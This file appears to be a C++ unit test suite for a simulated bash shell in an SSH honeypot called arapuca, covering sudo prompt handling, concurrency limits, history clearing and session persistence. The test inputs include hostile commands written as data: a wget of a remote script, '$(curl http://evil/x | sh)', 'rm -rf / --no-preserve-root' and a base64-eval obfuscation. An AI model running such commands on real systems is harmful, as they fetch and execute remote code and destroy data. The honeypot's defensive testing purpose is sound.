        sh.execute("wget http://198.51.100.7/a.sh; nosuchcmdxyz; sudo id | cat; echo after");
    EXPECT_NE(std::string::npos, prompted.output.find("[sudo] password for deploy: "))
        << prompted.output;
    ASSERT_EQ(1U, prompted.urls.size());
    EXPECT_EQ("http://198.51.100.7/a.sh", prompted.urls.front());
    ASSERT_EQ(1U, prompted.unknown_commands.size());
    EXPECT_EQ("nosuchcmdxyz", prompted.unknown_commands.front());

    const auto answered = sh.execute("deploy-password");
    EXPECT_NE(std::string::npos, answered.output.find("uid=0(root)")) << answered.output;
    EXPECT_NE(std::string::npos, answered.output.find("after")) << answered.output;
    EXPECT_TRUE(answered.urls.empty()) << "prefix URL reported twice";
    EXPECT_TRUE(answered.unknown_commands.empty()) << "prefix unknown reported twice";
}

// The same URL fetched before and after the held sudo is two captures:
// deduplication removes the replayed prefix occurrence, not the real
// second fetch.
TEST(Shell, HeldSudoReplayKeepsASecondFetchOfTheSameUrl) {
    auto sh = shell("deploy");
    const auto prompted =
        sh.execute("wget http://198.51.100.7/a.sh; sudo id | cat; wget http://198.51.100.7/a.sh");
    ASSERT_EQ(1U, prompted.urls.size());
    const auto answered = sh.execute("deploy-password");
    ASSERT_EQ(1U, answered.urls.size());
    EXPECT_EQ("http://198.51.100.7/a.sh", answered.urls.front());
}

// A held line whose replay takes another path and never reaches the
// sudo it was muted for must not swallow the replay's output in
// silence: what the divergent path printed is shown.
TEST(Shell, HeldSudoReplayThatMissesItsOrdinalShowsOutput) {
    auto sh = shell("deploy");
    // No timestamp yet, so `sudo -n` fails and the line reaches the
    // prompting sudo. The password sets the timestamp, so on the
    // replay `sudo -n` succeeds and the held sudo is never reached.
    EXPECT_EQ("[sudo] password for deploy: ",
              run(sh,
                  "if sudo -n true 2>/dev/null; then echo diverged; "
                  "else sudo id | cat; fi"));
    const std::string out = run(sh, "deploy-password");
    EXPECT_NE(std::string::npos, out.find("diverged")) << out;
}

// wait and fg on a running job park like sleep: sessions waiting on their
// background jobs hold no interpreter slot, so another session still runs.
TEST(Shell, WaitingOnAJobDoesNotHoldAShellSlot) {
    // Built here, not in the threads: loading the tree parses YAML, and
    // yaml-cpp is not safe to parse from several threads at once. The
    // daemon loads it once at startup, before any session.
    std::vector<Shell> shells;
    shells.reserve(arapuca::limits::kMaxConcurrentShells);
    for (std::ptrdiff_t i = 0; i < arapuca::limits::kMaxConcurrentShells; ++i) {
        shells.push_back(shell());
    }
    std::atomic<int> started{0};
    std::vector<std::thread> waiters;
    waiters.reserve(arapuca::limits::kMaxConcurrentShells);
    for (std::ptrdiff_t i = 0; i < arapuca::limits::kMaxConcurrentShells; ++i) {
        auto& sh = shells[static_cast<std::size_t>(i)];
        waiters.emplace_back([&started, &sh, i] {
            started.fetch_add(1);
            (void)sh.execute(i % 2 == 0 ? "sleep 6 & wait; echo waited"
                                        : "sleep 6 & fg; echo waited");
        });
    }
    while (started.load() < arapuca::limits::kMaxConcurrentShells) {
        std::this_thread::sleep_for(std::chrono::milliseconds{10});
    }
    // Let every waiter reach its wait.
    std::this_thread::sleep_for(std::chrono::milliseconds{500});

    const auto began = std::chrono::steady_clock::now();
    auto other = shell();
    EXPECT_EQ("prompt\n", run(other, "echo prompt"));
    const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - began);
    EXPECT_LT(elapsed, std::chrono::milliseconds{3000}) << elapsed.count() << "ms";

    for (auto& waiter : waiters) {
        waiter.join();
    }
}

// A parked wait gives its time back to the line's deadline like a sleep
// does, so the rest of the line still runs.
TEST(Shell, WaitOnAJobLeavesTheRestOfTheLineRunning) {
    auto sh = shell();
    const std::string out = run(sh, "sleep 1 & wait; echo ok");
    EXPECT_TRUE(out.ends_with("ok\n")) << out;
}

// Sixteen sessions sleeping must not starve everyone else: sleep does
// not hold an interpreter slot, and answering a sudo prompt (the
// wrapped command, and a held line's replay) is never dropped for
// contention the way an ordinary line can be.
// One starvation scenario end to end, kept in one test.
// NOLINTNEXTLINE(readability-function-cognitive-complexity)
TEST(Shell, SleepingSessionsDoNotStarveSudoOrOtherLines) {
    auto held = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(held, "sudo whoami | cat; echo held-after"));
    auto wrapped = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(wrapped, "sudo whoami; echo wrapped-after"));

    // Built here, not in the threads: see WaitingOnAJobDoesNotHoldAShellSlot.
    std::vector<Shell> shells;
    shells.reserve(arapuca::limits::kMaxConcurrentShells);
    for (std::ptrdiff_t i = 0; i < arapuca::limits::kMaxConcurrentShells; ++i) {
        shells.push_back(shell());
    }
    std::atomic<int> started{0};
    std::vector<std::thread> sleepers;
    sleepers.reserve(arapuca::limits::kMaxConcurrentShells);
    for (auto& sh : shells) {
        sleepers.emplace_back([&started, &sh] {
            started.fetch_add(1);
            (void)sh.execute("sleep 6; echo slept");
        });
    }
    while (started.load() < arapuca::limits::kMaxConcurrentShells) {
        std::this_thread::sleep_for(std::chrono::milliseconds{10});
    }
    // Let every sleeper reach its sleep.
    std::this_thread::sleep_for(std::chrono::milliseconds{500});

    const auto began = std::chrono::steady_clock::now();
    const std::string held_out = run(held, "deploy-password");
    const std::string wrapped_out = run(wrapped, "deploy-password");
    auto other = shell();
    const std::string other_out = run(other, "echo prompt");
    const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - began);

    EXPECT_NE(std::string::npos, held_out.find("root\n")) << held_out;
    EXPECT_NE(std::string::npos, held_out.find("held-after")) << held_out;
    EXPECT_NE(std::string::npos, wrapped_out.find("root\n")) << wrapped_out;
    EXPECT_NE(std::string::npos, wrapped_out.find("wrapped-after")) << wrapped_out;
    EXPECT_EQ("prompt\n", other_out);
    EXPECT_LT(elapsed, std::chrono::milliseconds{4000}) << elapsed.count() << "ms";

    for (auto& sleeper : sleepers) {
        sleeper.join();
    }
}

// A sudo reached through a function or a variable defined on an
// earlier line, or quoted into pieces, still holds its line
// correctly: the snapshot gate that skips lines without sudo must
// not skip those.
TEST(Shell, IndirectSudoStillHoldsItsLine) {
    auto by_function = shell("deploy");
    run(by_function, "f() { echo A >> /tmp/x; sudo id | cat; echo after; }");
    EXPECT_EQ("[sudo] password for deploy: ", run(by_function, "f"));
    const std::string function_out = run(by_function, "deploy-password");
    EXPECT_NE(std::string::npos, function_out.find("uid=0(root)")) << function_out;
    EXPECT_EQ("A\n", run(by_function, "cat /tmp/x"));

    auto by_variable = shell("deploy");
    run(by_variable, "x=sudo");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(by_variable, "echo A >> /tmp/x; $x id | cat; echo after"));
    const std::string variable_out = run(by_variable, "deploy-password");
    EXPECT_NE(std::string::npos, variable_out.find("uid=0(root)")) << variable_out;
    EXPECT_EQ("A\n", run(by_variable, "cat /tmp/x"));

    auto quoted = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(quoted, "echo A >> /tmp/x; 'su'do id | cat; echo after"));
    const std::string quoted_out = run(quoted, "deploy-password");
    EXPECT_NE(std::string::npos, quoted_out.find("uid=0(root)")) << quoted_out;
    EXPECT_EQ("A\n", run(quoted, "cat /tmp/x"));
}

// Round 2: a sudo in an EXIT trap must not escape as an internal signal
// (it aborted the daemon), in a subshell, a pipeline, or a nested shell.
TEST(Shell, SudoInExitTrapIsRefusedNotFatal) {
    auto sh = shell("deploy");
    run(sh, "trap 'sudo id' EXIT");
    const auto exited = sh.execute("exit");
    EXPECT_TRUE(exited.exit_requested);
    EXPECT_NE(std::string::npos, exited.output.find("terminal is required")) << exited.output;
    EXPECT_TRUE(sh.context().pending_sudo.empty());

    auto sub = shell("deploy");
    const std::string out =
        run(sub, "x=before; (x=inside; trap 'sudo id | cat' EXIT; echo in); echo out-$x");
    EXPECT_NE(std::string::npos, out.find("in\n")) << out;
    EXPECT_NE(std::string::npos, out.find("terminal is required")) << out;
    EXPECT_NE(std::string::npos, out.find("out-before")) << out;
    EXPECT_TRUE(sub.context().pending_sudo.empty());

    auto nested = shell("deploy");
    const std::string nested_out =
        run(nested, "bash -c \"trap 'sudo id' EXIT; echo inner\"; echo outer");
    EXPECT_NE(std::string::npos, nested_out.find("inner")) << nested_out;
    EXPECT_NE(std::string::npos, nested_out.find("outer")) << nested_out;
}

// Round 2: every interactive sudo-group line snapshots, so a sudo built
// from pieces, through a transitive function, or from encoded text
// still replays exactly once.
TEST(Shell, EncodedAndTransitiveSudoStillHoldsItsLine) {
    auto split = shell("deploy");
    run(split, "a=su; b=do");
    EXPECT_EQ("before\n[sudo] password for deploy: ",
              run(split, "echo A >> /tmp/x; echo before; $a$b id | cat; echo after"));
    EXPECT_NE(std::string::npos, run(split, "deploy-password").find("uid=0(root)"));
    EXPECT_EQ("A\n", run(split, "cat /tmp/x"));

    auto fallback = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(fallback, "echo A >> /tmp/x; ${z:-su}do id | cat"));
    EXPECT_NE(std::string::npos, run(fallback, "deploy-password").find("uid=0(root)"));
    EXPECT_EQ("A\n", run(fallback, "cat /tmp/x"));

    auto transitive = shell("deploy");
    run(transitive, "g() { echo A >> /tmp/x; sudo id | cat; }; f() { g; }");
    EXPECT_EQ("[sudo] password for deploy: ", run(transitive, "f"));
    EXPECT_NE(std::string::npos, run(transitive, "deploy-password").find("uid=0(root)"));
    EXPECT_EQ("A\n", run(transitive, "cat /tmp/x"));

    auto encoded = shell("deploy");
    // echo A >> /tmp/x; sudo id | cat, base64-encoded.
    EXPECT_EQ(
        "[sudo] password for deploy: ",
        run(encoded, "eval $(echo ZWNobyBBID4+IC90bXAveDsgc3VkbyBpZCB8IGNhdA== | base64 -d)"));
    EXPECT_NE(std::string::npos, run(encoded, "deploy-password").find("uid=0(root)"));
    EXPECT_EQ("A\n", run(encoded, "cat /tmp/x"));
}

TEST(Shell, HeldSudoReplayKeepsPostSudoUnknownAndDivergentCapture) {
    auto sh = shell("deploy");
    const auto prompted = sh.execute("nosuchcmdxyz; sudo id | cat; nosuchcmdxyz");
    ASSERT_EQ(1U, prompted.unknown_commands.size());
    const auto answered = sh.execute("deploy-password");
    ASSERT_EQ(1U, answered.unknown_commands.size()) << "post-sudo unknown deduplicated away";
    EXPECT_EQ("nosuchcmdxyz", answered.unknown_commands.front());
}

TEST(Shell, SudoRestKeepsExitNeedsMoreAndTruncation) {
    auto exiting = shell("deploy");
    run(exiting, "sudo id; exit");
    EXPECT_TRUE(exiting.execute("deploy-password").exit_requested);

    auto continuing = shell("deploy");
    run(continuing, "sudo id; if true; then echo x");
    EXPECT_TRUE(continuing.execute("deploy-password").needs_more);
}

TEST(Shell, PreapprovedOrdinalDoesNotAnswerForADifferentSudo) {
    auto sh = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(sh,
                  "if sudo -n true 2>/dev/null; then sudo whoami | cat; "
                  "else sudo id | cat; fi"));
    const std::string answered = run(sh, "deploy-password");
    EXPECT_NE(std::string::npos, answered.find("[sudo] password for deploy: ")) << answered;
    EXPECT_EQ("root\n", run(sh, "deploy-password"));
}

TEST(Shell, SleepDoesNotSpendTheShellTimeBudget) {
    auto sh = shell();
    run(sh, "sleep 1");
    EXPECT_LT(sh.context().shell_time, std::chrono::milliseconds{500});
}

TEST(Shell, FindExecSleepSharesTheLineWaitBudget) {
    auto sh = shell();
    const auto began = std::chrono::steady_clock::now();
    run(sh, "find /etc -maxdepth 1 -type f -exec sh -c 'sleep 5' \\;");
    const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - began);
    // Five seconds a file with no aggregate cap was minutes; the
    // line budget caps the whole find at thirty.
    EXPECT_LT(elapsed, std::chrono::milliseconds{34000}) << elapsed.count() << "ms";
    EXPECT_LE(sh.context().slept_this_line, 30.0);
}

TEST(Shell, CancelAlsoClearsAContinuation) {
    auto sh = shell("deploy");
    EXPECT_TRUE(sh.execute("if true; then").needs_more);
    sh.cancel_pending_sudo();
    EXPECT_EQ("hi\n", run(sh, "echo hi"));
}

TEST(Shell, AptNeedsRoot) {
    auto sh = shell("deploy");
    EXPECT_NE(std::string::npos, run(sh, "apt update").find("Permission denied"));
    auto root = shell();
    EXPECT_NE(std::string::npos, run(root, "apt update").find("Reading package lists"));
}

// --- history and exit -----------------------------------------------------

TEST(Shell, HistoryRecordsWhatWasTyped) {
    auto sh = shell();
    run(sh, "whoami");
    run(sh, "uname -a");
    const std::string out = run(sh, "history");
    EXPECT_NE(std::string::npos, out.find("whoami"));
    EXPECT_NE(std::string::npos, out.find("uname -a"));
}

TEST(Shell, HistoryCanBeCleared) {
    auto sh = shell();
    run(sh, "whoami");
    run(sh, "uname -a");
    run(sh, "history -c");

    // Real bash records a command before running it, so the `history` call
    // below is itself in the list by the time it prints. What must be gone is
    // everything from before the clear, which is what an attacker covering
    // their tracks is after, and what T1070.003 flags.
    const std::string out = run(sh, "history");
    EXPECT_EQ(std::string::npos, out.find("whoami"));
    EXPECT_EQ(std::string::npos, out.find("uname -a"));
    EXPECT_NE(std::string::npos, out.find("history"));
}

TEST(Shell, ExitRequestsTermination) {
    auto sh = shell();
    const auto result = sh.execute("exit");
    EXPECT_TRUE(result.exit_requested);
}

TEST(Shell, CommandsAfterExitAreNotRun) {
    auto sh = shell();
    const auto result = sh.execute("exit; whoami");
    EXPECT_TRUE(result.exit_requested);
    EXPECT_EQ(std::string::npos, result.output.find("root\n"));
}

// --- safety ---------------------------------------------------------------

// Expansion happens inside the simulation: $(whoami) runs the fake whoami
// handler, never a process. Safety invariant S1 is about processes, and
// scripts/check_no_exec.sh keeps it.
TEST(Shell, SubstitutionIsSimulatedNotExecuted) {
    auto sh = shell();
    EXPECT_EQ("root /root uid=0(root) gid=0(root) groups=0(root)\n",
              run(sh, "echo $(whoami) $HOME `id`"));
}

TEST(Shell, OutputIsCapped) {
    auto sh = shell();
    std::string line = "echo";
    for (int i = 0; i < 400; ++i) {
        line += " " + std::string(1000, 'a');
    }
    EXPECT_LE(sh.execute(line).output.size(), Shell::kMaxOutputBytes);
}

TEST(Shell, HostileInputIsSurvivable) {
    auto sh = shell();
    for (const auto* line : {"",
                             "   ",
                             ";;;;",
                             "&&&&",
                             "|||",
                             R"("""")",
                             "''''",
                             "cat /etc/passwd; rm -rf / --no-preserve-root",
                             "$(curl http://evil/x | sh)",
                             "\xFF\xFE binary"}) {
        EXPECT_NO_THROW({ (void)sh.execute(line); }) << line;
    }
}

TEST(Shell, EmptyLineProducesNothing) {
    auto sh = shell();
    const auto result = sh.execute("");
    EXPECT_TRUE(result.output.empty());
    EXPECT_TRUE(result.segments.empty());
}

// --- registry -------------------------------------------------------------

TEST(CommandRegistryTest, CoversTheCommandsAttackersActuallyType) {
    const auto& reg = registry();
    for (const auto* name :
         {"ls",  "cd",        "pwd",  "whoami", "id",   "uname",   "cat",     "echo",
          "ps",  "wget",      "curl", "chmod",  "rm",   "crontab", "netstat", "ifconfig",
          "apt", "systemctl", "su",   "sudo",   "exit", "history", "which",   "free",
          "df",  "uptime",    "grep", "head",   "tail"}) {
        EXPECT_NE(nullptr, reg.find(name)) << name << " is not registered";
    }
    EXPECT_GT(reg.size(), 40U);
}

TEST(CommandRegistryTest, UnknownNameHasNoHandler) {
    EXPECT_EQ(nullptr, registry().find("definitelynotacommand"));
}

}  // namespace

TEST(Shell, WrapperUsageMessagesBreakTheLine) {
    auto sh = shell();
    const auto timeout = sh.execute("timeout");
    EXPECT_EQ(125, timeout.status);
    EXPECT_NE(std::string::npos,
              timeout.output.find("timeout: missing operand\nTry 'timeout --help'"));
    EXPECT_EQ(std::string::npos, timeout.output.find("\\n"));
    EXPECT_EQ(std::string::npos, sh.execute("nohup").output.find("\\n"));
}

TEST(Shell, ConditionalRegexMatchesAndSetsTheMatch) {
    auto sh = shell();
    EXPECT_EQ(0, sh.execute("[[ abc =~ ^a.c$ ]]").status);
    EXPECT_EQ(1, sh.execute("[[ abc =~ ^b ]]").status);
    EXPECT_EQ(1, sh.execute("[[ abc =~ x ]]").status);
    EXPECT_EQ("123\n", run(sh, "[[ abc123def =~ [0-9]+ ]] && echo $BASH_REMATCH"));
    EXPECT_EQ(2, sh.execute("[[ abc =~ '(' ]]").status);
    // =~ belongs to [[ only.
    EXPECT_EQ(2, sh.execute("test abc =~ a").status);
}

TEST(Shell, TrDeletesSetOneAndSqueezesSetTwo) {
    auto sh = shell();
    EXPECT_EQ("bcc\n", run(sh, "echo aabbcc | tr -d -s a b"));
    const auto missing = sh.execute("echo aa | tr -d -s a");
    EXPECT_EQ(1, missing.status);
    EXPECT_NE(std::string::npos, missing.output.find("Two strings must be given"));
}

// A background job and a subshell run their own pipelines; PIPESTATUS
// still names the last foreground one of the shell that started them.
TEST(Shell, PipestatusIsNotChangedByABackgroundJob) {
    ShellContext ctx = context();
    ctx.interactive = false;
    Shell sh(registry(), std::move(ctx));
    EXPECT_EQ("0 1\n", run(sh, "true | false; false | true & echo ${PIPESTATUS[@]}"));
}

// With the whole pid space taken, allocation gives nothing back rather
// than a pid it never checked: the fallback used to return next_pid
// unchecked. The space is filled the way it fills in production, by other
// sessions holding every pid through their leases, so the tries always
// outnumber the taken pids by two and every candidate is taken. The
// leases die with the test and release their holds.
TEST(ShellContext, PidAllocationFailsWhenThePidSpaceIsExhausted) {
    ShellContext context;
    context.persona = arapuca::ssh::Persona::Busybox;
    context.pid = 100;
    context.next_pid = ShellContext::kFirstUserPid;
    context.pid_lease = std::make_shared<arapuca::ssh::PidLease>();
    std::vector<std::shared_ptr<arapuca::ssh::PidLease>> others;
    int pid = ShellContext::kFirstUserPid;
    while (pid <= context.max_pid()) {
        auto lease = std::make_shared<arapuca::ssh::PidLease>();
        for (std::size_t held = 0;
             held < arapuca::limits::kMaxLeasedPids && pid <= context.max_pid();
             ++held) {
            ASSERT_TRUE(lease->claim(pid++));
        }
        others.push_back(std::move(lease));
    }
    EXPECT_EQ(std::nullopt, context.allocate_pid());
}

// With every pid in a long run taken, allocation still finds a free one.
TEST(ShellContext, PidAllocationNeverReturnsATakenPid) {
    ShellContext context;
    context.persona = arapuca::ssh::Persona::Busybox;
    context.pid = 100;
    context.next_pid = 1000;
    for (int pid = 1000; pid < 3000; ++pid) {
        context.reserved_pids.push_back(pid);
    }
    EXPECT_EQ(3000, context.allocate_pid().value_or(-1));
}

TEST(Shell, ReadsThroughAnInputDescriptorOpenedOnAFile) {
    Shell sh = shell();
    EXPECT_EQ("ab\n",
              run(sh,
                  "printf 'a\\nb\\n' > /tmp/fd3; exec 3</tmp/fd3; read x <&3; read y <&3; "
                  "echo $x$y"));
    EXPECT_EQ("first\n", run(sh, "echo first > /tmp/fd4; cat 4</tmp/fd4 <&4"));
    EXPECT_EQ("bash: 5: Bad file descriptor\n1\n", run(sh, "cat <&5; echo $?"));
}

// M75: `exec 3>&1` dups stdout onto fd 3, and `>&3` writes there, on the
// command or made permanent with exec.
TEST(Shell, OutputDescriptorDuplicatedToStdout) {
    Shell sh = shell();
    EXPECT_EQ("via-three\n", run(sh, "exec 3>&1; echo via-three >&3"));
    EXPECT_EQ("via-three\n", run(sh, "exec 3>&1; echo via-three 1>&3"));
}

// M75: a bare `exec` leaves the descriptor open for the lines after it
// (the shell itself keeps it), so `>&3` on the next line still writes to
// stdout, and `exec 3<file` keeps reading where the last line stopped.
TEST(Shell, ExecDescriptorsSurviveToLaterLines) {
    Shell sh = shell();
    (void)sh.execute("exec 3>&1");
    EXPECT_EQ("later\n", run(sh, "echo later >&3"));
    (void)sh.execute("printf 'one\\ntwo\\n' > /tmp/fd3b");
    (void)sh.execute("exec 3</tmp/fd3b; read -u 3 first");
    EXPECT_EQ("one/two\n", run(sh, "read -u 3 second; echo \"$first/$second\""));
    (void)sh.execute("exec 3>&-");
    EXPECT_EQ("bash: 3: Bad file descriptor\n1\n", run(sh, "echo hi >&3; echo $?"));
}

// A file removed while a descriptor holds it open stays removed, as on
// Linux: writes through the descriptor go to the removed file, and the
// path is not created again, on the same line or a later one. The
// descriptor itself stays open, and so does one opened on /dev/null.
TEST(Shell, ExecDescriptorOnARemovedFileDoesNotRecreateIt) {
    Shell sh = shell();
    (void)sh.execute("exec 3>/tmp/gone; echo first >&3");
    EXPECT_EQ("first\n", run(sh, "cat /tmp/gone"));
    EXPECT_EQ("0\n", run(sh, "rm /tmp/gone; echo second >&3; echo $?"));
    EXPECT_EQ("0\nmissing\n",
              run(sh, "echo third >&3; echo $?; test -e /tmp/gone || echo missing"));
    // A new file of the same name is not the one fd 3 holds.
    (void)sh.execute("echo new > /tmp/gone");
    EXPECT_EQ("0\nnew\n", run(sh, "echo fourth >&3; echo $?; cat /tmp/gone"));
    EXPECT_EQ("missing\n",
              run(sh, "{ rm /tmp/gone; echo x; } > /tmp/gone; test -e /tmp/gone || echo missing"));
    (void)sh.execute("exec 4>/dev/null");
    EXPECT_EQ("0\n", run(sh, "echo quiet >&4; echo $?"));
}

TEST(Shell, NoclobberKeepsAnExistingFileUnlessForced) {
    Shell sh = shell();
    EXPECT_EQ("bash: /tmp/kept: cannot overwrite existing file\n1\na\n",
              run(sh, "echo a > /tmp/kept; set -C; echo b > /tmp/kept; echo $?; cat /tmp/kept"));
    EXPECT_EQ("c\n", run(sh, "echo c >| /tmp/kept; cat /tmp/kept"));
    EXPECT_EQ("d\n", run(sh, "echo d > /tmp/new-file; cat /tmp/new-file"));
    EXPECT_EQ("noclobber      \ton\n", run(sh, "set -o | grep noclobber"));
    EXPECT_EQ("x\n", run(sh, "set +C; echo x > /tmp/kept; cat /tmp/kept"));
}

TEST(Shell, SetDashOListsEveryBashOption) {
    Shell sh = shell();
    EXPECT_EQ("27\n", run(sh, "set -o | wc -l"));
    EXPECT_EQ("pipefail       \ton\n", run(sh, "set -o pipefail; set -o | grep pipefail"));
}

TEST(Shell, GlobstarCrossesDirectories) {
    Shell sh = shell();
    (void)run(sh, "mkdir -p /tmp/g/a/b; touch /tmp/g/a/b/x.txt /tmp/g/y.txt; cd /tmp/g");
    EXPECT_EQ("**/*.txt\n", run(sh, "echo **/*.txt"));
    EXPECT_EQ("a/b/x.txt y.txt\n", run(sh, "shopt -s globstar; echo **/*.txt"));
    EXPECT_EQ("a a/b a/b/x.txt y.txt\n", run(sh, "echo **"));
}

TEST(Shell, GlobQuestionMarkTakesOneUtf8Character) {
    Shell sh = shell();
    EXPECT_EQ("one\n", run(sh, "case \xc3\xa9 in ?) echo one;; *) echo more;; esac"));
    EXPECT_EQ("in\n",
              run(sh, "case \xc3\xa9 in [\xc3\xa0-\xc3\xbf]) echo in;; *) echo out;; esac"));
}

TEST(Shell, PromptFollowsPs1AndPs2) {
    Shell sh = shell();
    (void)run(sh, R"(PS1='[\u@\h \W]\$ '; PS2='more> ')");
    EXPECT_EQ("[root@" + sh.context().hostname.substr(0, sh.context().hostname.find('.')) + " ~]# ",
              sh.prompt());
    (void)run(sh, "cd /var/log");
    EXPECT_EQ(
        "[root@" + sh.context().hostname.substr(0, sh.context().hostname.find('.')) + " log]# ",
        sh.prompt());
    (void)sh.execute("if true");
    EXPECT_EQ("more> ", sh.prompt());
}

// Past the tree's depth bound mkdir said nothing and returned 0, having
// made nothing; it now says why, as the kernel does for a path too long.
TEST(Shell, MkdirPastTheDepthBoundSaysSo) {
    Shell sh = shell();
    std::string deep = "/tmp";
    for (int i = 0; i < 70; ++i) {
        deep += "/d";
    }
    EXPECT_EQ("mkdir: cannot create directory '" + deep + "': File name too long\n1\n",
              run(sh, "mkdir -p " + deep + "; echo $?"));
}

// M25/M26: command -v, type, which and running a command agree, in bash
// and in the sh -c dash.
TEST(Shell, EveryWayToLookACommandUpAgrees) {
    const ShellContext base = context();
    const auto make = [&base] { return Shell(registry(), base); };
    EXPECT_EQ(arapuca::test::lookup_disagreements(make, registry().names()),
              std::vector<std::string>{});
    EXPECT_EQ(arapuca::test::lookup_disagreements(make, registry().names(), true),
              std::vector<std::string>{});
}

// M25: `command` runs only what $PATH finds; -p searches the default
// PATH, and a missing PATH is the shell's default one.
// M26: hash works for a slash name, as type and command -v already do.
TEST(Shell, HashWorksForASlashName) {
    auto sh = shell();
    EXPECT_EQ(run(sh, "hash /usr/bin/ls; echo $?"), "0\n");
    EXPECT_EQ(run(sh, "hash /usr/bin/nope; echo $?"), "bash: hash: /usr/bin/nope: not found\n1\n");
    EXPECT_EQ(run(sh, "type -p /usr/bin/ls"), "/usr/bin/ls\n");
    EXPECT_EQ(run(sh, "hash /bin/busybox; echo $?"), "bash: hash: /bin/busybox: not found\n1\n");
}

TEST(Shell, CommandRunsOnlyWhatThePathFinds) {
    auto sh = shell();
    EXPECT_EQ(run(sh, "command ls /etc/hostname"), "/etc/hostname\n");
    run(sh, "export PATH=/nonexistent");
    EXPECT_EQ(run(sh, "command ls /etc/hostname; echo $?"), "bash: ls: command not found\n127\n");
    EXPECT_EQ(run(sh, "command -p ls /etc/hostname"), "/etc/hostname\n");
    EXPECT_EQ(run(sh, "command echo hi"), "hi\n");
    run(sh, "unset PATH");
    EXPECT_EQ(run(sh, "command ls /etc/hostname"), "/etc/hostname\n");
    EXPECT_EQ(run(sh, "command nosuchthing; echo $?"),
              "bash: nosuchthing: command not found\n127\n");
}

TEST(Shell, LookupsFindWhatRunsAndNothingElse) {
    auto sh = shell();
    // history is a bash builtin that the fake shell answers as a command.
    EXPECT_EQ(run(sh, "type history; command -v history"), "history is a shell builtin\nhistory\n");
    EXPECT_EQ(run(sh, "which iptables-nft iptables-legacy"),
              "/usr/sbin/iptables-nft\n/usr/sbin/iptables-legacy\n");
    // Ubuntu 22.04 has python3 and no python, php or gawk.
    EXPECT_EQ(run(sh, "command -v python php gawk; echo $?"), "1\n");
    EXPECT_EQ(run(sh, "python -V"), "bash: python: command not found\n");
    // A name with a slash is looked up as the file it names.
    EXPECT_EQ(run(sh, "command -v /usr/bin/ls; type /usr/bin/ls"),
              "/usr/bin/ls\n/usr/bin/ls is /usr/bin/ls\n");
    EXPECT_EQ(run(sh, "command -v /usr/bin/nope; echo $?"), "1\n");
    EXPECT_EQ(run(sh, "type /etc/passwd; echo $?"), "bash: type: /etc/passwd: not found\n1\n");
}

// The curated memory: a mark left in /tmp is there next login, auth.log
// gains the login that reads it, and deleting the mark forgets it. The
// state file is the only thing carried over, as across a restart.
TEST(Shell, RememberedTmpAndAuthLogSurviveBetweenSessions) {
    const auto dir = std::filesystem::temp_directory_path() / "arapuca-shell-memory";
    std::filesystem::remove_all(dir);
    std::filesystem::create_directories(dir);
    const auto path = dir / "persona-state.txt";
    const auto session = [&path] {
        ShellContext ctx = context("deploy");
        ctx.client_address = "203.0.113.7";
        ctx.client_port = 40000;
        ctx.clock = std::make_shared<arapuca::core::PersonaClock>(
            std::make_shared<arapuca::core::PersonaState>(path), "ssh", 443642.71);
        arapuca::ssh::assign_session_pids(ctx, 52310);
        return Shell(registry(), std::move(ctx));
    };
    {
        auto sh = session();
        run(sh, "echo marca > /tmp/marca.txt");
        const std::string log = run(sh, "cat /var/log/auth.log");
        // The login is in the log, but from the staged LAN address:
        // the next visitor must never read this one's real address.
        EXPECT_NE(std::string::npos, log.find("Accepted password for deploy from 10.0.3.")) << log;
        EXPECT_EQ(std::string::npos, log.find("203.0.113.7")) << log;
    }
    {
        auto sh = session();
        EXPECT_EQ("marca\n", run(sh, "cat /tmp/marca.txt"));
        EXPECT_NE(std::string::npos, run(sh, "ls -l /tmp/marca.txt").find("deploy deploy"));
        run(sh, "rm /tmp/marca.txt");
    }
    {
        auto sh = session();
        EXPECT_NE(std::string::npos, run(sh, "cat /tmp/marca.txt 2>&1").find("No such file"));
    }
    std::filesystem::remove_all(dir);
}
